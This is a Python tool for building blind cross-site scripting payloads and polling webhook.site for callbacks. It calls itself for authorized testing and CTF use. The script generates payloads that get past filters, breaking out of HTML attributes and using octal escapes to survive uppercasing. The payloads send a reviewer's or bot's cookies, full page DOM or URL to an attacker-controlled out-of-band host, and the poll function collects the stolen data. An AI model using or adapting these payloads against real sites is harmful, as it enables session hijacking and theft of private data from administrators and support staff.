#!/usr/bin/env python3
"""Build filter-bypassing blind-XSS exfil payloads and poll an OOB collaborator.

Blind XSS = your JS fires in a context you never see (an admin/HR/support
reviewer's browser, a headless bot that visits submitted URLs). You confirm and
exfiltrate only via an out-of-band (OOB) callback. This tool builds the payload
and (optionally) polls webhook.site for the callback.

Authorized testing / CTF use only.

Examples
--------
# Reflected/stored into a single-quoted HTML attribute, target uppercases input,
# escapes " but not ' (PHP htmlspecialchars ENT_COMPAT). Steal the bot's cookie:
python3 xss_exfil.py --collab https://webhook.site/<token>/c=? \
    --context attr-single --filter upper --goal cookie

# Same, but exfiltrate the whole reviewer-only page (DOM) instead of the cookie:
python3 xss_exfil.py --collab https://webhook.site/<token>/d=? \
    --context attr-single --goal dom

# Poll webhook.site for the callback carrying the loot:
python3 xss_exfil.py --poll <webhook-token>
"""
import argparse, json, sys, time, urllib.parse, urllib.request


def make_enc(filt, jq):
    """Return a function that turns a Python string into a JS string literal
    delimited by `jq` (the quote char that does NOT delimit the event handler, so
    the two never collide). With filt=='upper', every ASCII letter is octal-escaped
    (\\NNN): a strtoupper()/toupper() filter leaves digits and backslashes alone, so
    the string content survives case-folding. Keywords like `document`/`window` are
    unreachable under such a filter, which is why the element is reached via the
    all-caps named global XYZ (from id=XYZ) instead."""
    def enc(s):
        if filt == "upper":
            body = "".join("\\%03o" % ord(c) if (c.isalpha() and c.isascii()) else c
                           for c in s)
        else:
            body = s.replace("\\", "\\\\").replace(jq, "\\" + jq)
        return jq + body + jq
    return enc


def build_js(collab, goal, filt, jq):
    """JS that exfiltrates `collab` + loot by navigating the reviewer's page."""
    enc = make_enc(filt, jq)
    DOC = f"XYZ[{enc('ownerDocument')}]"
    WIN = f"{DOC}[{enc('defaultView')}]"
    nav = f"{WIN}[{enc('location')}]="
    euc = f"{WIN}[{enc('encodeURIComponent')}]"
    if goal == "cookie":
        loot = f"{DOC}[{enc('cookie')}]"
    elif goal == "dom":
        loot = f"{DOC}[{enc('documentElement')}][{enc('outerHTML')}]"
    else:  # url only (proof of execution / SSRF-style reach)
        loot = f"{WIN}[{enc('location')}][{enc('href')}]"
    return f"{nav}{enc(collab)}+{euc}({loot})"


def build_payload(collab, context, goal, filt, trigger):
    # The JS string-literal quote (jq) is always the opposite of the quote that
    # delimits the event handler, so they never collide.
    # attr contexts: don't close the tag — inject new attributes into the EXISTING
    # element (usually an <input value='...'>), then re-open a quote to swallow the
    # original trailing quote so the tag stays valid. AUTOFOCUS+ONFOCUS fires with
    # no user interaction, which matters for a headless reviewer bot.
    if context == "attr-single":  # value='INPUT' -> break out with '; handler in '
        js = build_js(collab, goal, filt, '"')
        return f"' ID=XYZ AUTOFOCUS ONFOCUS='{js}' X='"
    if context == "attr-double":  # value="INPUT" -> break out with "; handler in "
        js = build_js(collab, goal, filt, "'")
        return f'" ID=XYZ AUTOFOCUS ONFOCUS="{js}" X="'
    # html: raw HTML context, inject a whole element; handler in ", JS strings in '.
    js = build_js(collab, goal, filt, "'")
    if trigger == "img-onerror":
        return f'<IMG ID=XYZ SRC=X ONERROR="{js}">'
    return f'<INPUT ID=XYZ AUTOFOCUS ONFOCUS="{js}">'


def poll(token, needle="/c=", tries=20, delay=3):
    url = f"https://webhook.site/token/{token}/requests?sorting=newest"
    for _ in range(tries):
        req = urllib.request.Request(url, headers={"Accept": "application/json"})
        data = json.loads(urllib.request.urlopen(req, timeout=30).read().decode())
        for item in data.get("data", []):
            u = urllib.parse.unquote(item.get("url", ""))
            if needle in u:
                return u
        time.sleep(delay)
    return None


def main():
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--collab", help="OOB callback URL prefix, loot is appended")
    p.add_argument("--context", default="attr-single",
                   choices=["attr-single", "attr-double", "html"],
                   help="where your input lands in the reviewer's HTML")
    p.add_argument("--goal", default="cookie", choices=["cookie", "dom", "url"])
    p.add_argument("--filter", default="none", choices=["none", "upper"],
                   help="'upper' if the app uppercases input (needs octal escaping)")
    p.add_argument("--trigger", default="autofocus",
                   choices=["autofocus", "img-onerror"])
    p.add_argument("--poll", metavar="TOKEN", help="poll webhook.site token instead")
    p.add_argument("--needle", default="/c=", help="substring that marks the callback")
    a = p.parse_args()
    if a.poll:
        hit = poll(a.poll, a.needle)
        print(hit if hit else "[-] no callback yet", file=sys.stderr if not hit else sys.stdout)
        sys.exit(0 if hit else 1)
    if not a.collab:
        p.error("--collab is required unless --poll is used")
    pl = build_payload(a.collab, a.context, a.goal, a.filter, a.trigger)
    if a.filter == "upper" and pl != pl.upper():
        print("[!] WARNING: payload still contains lowercase; it won't survive "
              "the uppercasing filter:\n" + pl, file=sys.stderr)
    print(pl)


# --- self-check: payload survives the uppercasing filter and is well-formed ---
def _selfcheck():
    pl = build_payload("https://x.test/c=?", "attr-single", "cookie", "upper", "autofocus")
    assert pl == pl.upper(), "upper-filter payload must be all-caps safe"
    assert "ID=XYZ" in pl and "AUTOFOCUS" in pl and "ONFOCUS" in pl
    assert "\\143\\157\\157\\153\\151\\145" in pl  # octal for 'cookie'
    assert pl.startswith("' ID=XYZ")  # breaks out of value='...'
    # none-filter html context should be valid-looking and NOT octal-escaped
    h = build_payload("https://x.test/c=?", "html", "cookie", "none", "img-onerror")
    assert h.startswith("<IMG ID=XYZ") and "ownerDocument" in h
    print("selfcheck OK")


if __name__ == "__main__":
    if len(sys.argv) == 2 and sys.argv[1] == "--selfcheck":
        _selfcheck()
    else:
        main()
